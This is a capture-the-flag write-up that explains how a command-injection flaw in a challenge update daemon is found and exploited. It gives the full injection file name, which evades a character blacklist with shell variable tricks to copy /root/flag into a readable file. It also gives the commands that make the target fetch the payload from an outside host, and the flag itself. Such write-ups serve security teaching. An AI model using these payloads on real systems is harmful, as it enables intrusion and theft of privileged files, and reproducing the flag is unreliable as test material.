# 23 Nissepost 3: CISO-nissens fix (Reversing, 1000)

Flag: `NC3{c1s0_n1ss3ns_v1b3_f1x_låst3_0s_ud3_1g3n}`

## What changed since challenge 22

The instance ships `pkg/postd` v3.21.13 (`NPV:3.21.13` marker) and the same
`nissepost` client. Two ops are still served, `status` and `update`, both as
JSON through the RSA-OAEP + AES-256-CBC + zlib session of challenge 21:

```
{"op":"status"} -> {"ok":true,"status":"strammet","kørende":"3.21.13","kø":"1337",...}
{"op":"update","url":...,"md5":...}
```

The CISO hardened the update path. From `objdump -d` of `work/pkg/postd`
(full listing in `tmp/postd3.asm`):

| address | change |
| --- | --- |
| `0x3fb9` | new `opendir`/`readdir`/`closedir` loop: the update binary is now *discovered* by scanning the extracted directory, `stat`ing each entry, requiring a regular file, skipping `.` and `..`, and keeping the alphabetically smallest valid name |
| `0x3ef8` | new name validator: length 1..160, must contain the substring at `0x6134` (any name starting `postd` passes), every byte printable (`0x20..0x7e`), and no byte from the blacklist at `0x690f` = ``./|&`'"<>()\`` |
| `0x665c` | v2's `cd '%s' && sh '%s' >'%s' 2>&1` (which ran `pre.sh`) is gone; the only shell string left is `chmod +x %s/%s` |
| `0x666b`,`0x6676`,`0x6690` | `%s/pending`, `mkdir -p '%s' 2>/dev/null`, `cp -f '%s/%s' '%s/postd' 2>/dev/null` - the package is staged, not activated |
| `0x66b8` | the accepted reply gained `"kørende":"%s"` and `"rettigheder":"ok"` |

So v3 no longer runs a script as root. It only runs `chmod +x <dir>/<name>`.

## The bug

`chmod +x %s/%s` is built with `snprintf` and handed to the `popen` helper at
`0x2d04` **unquoted**, so the file name is word-split by `sh`. The blacklist
only removes twelve characters, which leaves letters, digits, space, `;`,
`$`, `{`, `}`, `[`, `]`, `*`, `?`, `%`, `=`, `+`, `:`, `@`, `,`, `!`, `#`,
`^`, `~`, `-`, `_` available for the file name.

`/` is blacklisted, so absolute paths have to be assembled from variables.
`${PATH%%[a-z]*}` strips the longest suffix starting with a lowercase letter
and leaves a single `/`. `$IFS` gives the spaces that `sh` needs to split the
injected words. `/root/flag.txt` is reached as `${s}root${s}flag*` (the glob
avoids the blacklisted `.`), and the state directory as
`${NP_STATE_DIR:-${s}opt${s}nissepostd}${s}version`.

## The read-back channel

The update reply echoes `"installeret":"%s"`, which `postd` reads from
`<state>/version`. A candidate that is *not* strictly newer than the installed
version is rejected before anything is overwritten, but the reply still prints
that field, so a rejected update is a clean read of `<state>/version`.

## The exploit

One package, sent twice. The zip has a single ELF entry (a copy of
`work/pkg/postd` with the marker patched from `NPV:3.21.12`-style to
`NPV:9.9.13`) whose name carries the injection:

```
postd;s=${PATH%%[a-z]*};d=${NP_STATE_DIR:-${s}opt${s}nissepostd};cp$IFS${s}root${s}flag*$IFS$d${s}version
```

`postd` picks that name because it is the only valid entry, runs
`chmod +x <dir>/postd;s=/;d=/opt/nissepostd;cp /root/flag* /opt/nissepostd/version`,
and the copy lands the flag in `<state>/version`.

```sh
cd work/rev_nissepost-3-ciso-nissens-fix
H=nissepost-3-ciso-nissens-fix-84609f2962f459e5-ctf.challs.challenges-nc3ctf.dk
# package hosted on catbox: https://files.catbox.moe/p94189.zip
./nissepost $H 1337 '{"op":"update","url":"https://files.catbox.moe/p94189.zip","md5":"fef3957e7208788d976abcece78dc093"}'
./nissepost $H 1337 '{"op":"update","url":"https://files.catbox.moe/p94189.zip","md5":"fef3957e7208788d976abcece78dc093"}'
```

First call is accepted (`"accepted":true,"pakke_klargjort":true,"rettigheder":"ok"`),
second is rejected and prints the flag:

```
{"ok":true,"accepted":false,"reason":"candidate-not-newer",
 "detail":"kandidatens version (9.9.13) skal være strengt højere end installeret (NC3{c1s0_n1ss3ns_v1b3_f1x_låst3_0s_ud3_1g3n})",
 "installeret":"NC3{c1s0_n1ss3ns_v1b3_f1x_låst3_0s_ud3_1g3n}","kandidat":"9.9.13","kørende":"3.21.13"}
```

```sh
./bin/ctf submit 23 'NC3{c1s0_n1ss3ns_v1b3_f1x_låst3_0s_ud3_1g3n}'   # Correct
```

## Traps found on the way

- The candidate version must be **strictly higher** than the installed one, so
  the marker has to be bumped for every accepted package; the version is
  compared as `major.minor.patch`, so `9.9.10` beats `9.9.9`.
- A name containing `/` is rejected outright, which is what makes the
  `${PATH%%[a-z]*}` trick necessary.
- `pre.sh` still ships in the package but is ignored in v3; only the binary is
  `chmod`ed and copied to `<state>/pending/postd`, and activation waits for a
  "planned service window" that never comes.
- `rettigheder` is a constant string, not the `chmod` output, so the injected
  command's stdout is not a channel; only `<state>/version` is.
